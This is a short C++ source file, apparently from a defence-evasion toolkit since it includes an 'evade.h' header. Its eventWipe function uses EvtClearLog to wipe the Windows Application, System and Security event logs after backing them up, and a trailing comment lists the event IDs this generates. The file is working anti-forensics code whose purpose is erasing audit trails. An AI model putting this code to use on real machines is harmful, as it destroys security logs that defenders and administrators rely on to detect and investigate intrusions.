#include <Windows.h>
#include <winevt.h>
#include <iostream>
#include <string>
#include "evade.h"

#pragma comment(lib, "wevtapi.lib") //for windows function

void eventWipe() {
    LPCWSTR logName1 = L"Application";
    LPCWSTR logName2 = L"System";
    LPCWSTR logName3 = L"Security";

    LPCWSTR backupPath1 =
        L"C:\\EventLogBackups\\Application_b4_clear.evtx";
    LPCWSTR backupPath2 =
        L"C:\\EventLogBackups\\System_b4_clear.evtx";
    LPCWSTR backupPath3 =
        L"C:\\EventLogBackups\\Security_b4_clear.evtx";


    if (EvtClearLog(NULL, logName1, backupPath1, 0)) {
        std::wcout << L"Successfully cleared the "
                   << logName1 << L" log." << std::endl;
    } else {
        std::wcerr << L"Failed to clear log "
                   << logName1 << L"." << std::endl;
    }

    if (EvtClearLog(NULL, logName2, backupPath2, 0)) {
        std::wcout << L"Successfully cleared the "
                   << logName2 << L" log." << std::endl;
    } else {
        std::wcerr << L"Failed to clear log "
                   << logName2 << L"." << std::endl;
    }

    if (EvtClearLog(NULL, logName3, backupPath3, 0)) {
        std::wcout << L"Successfully cleared the "
                   << logName3 << L" log." << std::endl;
    } else {
        std::wcerr << L"Failed to clear log "
                   << logName3 << L"." << std::endl;
    }

    return;
}

// fyi this script will generate event IDs 104 and 1102.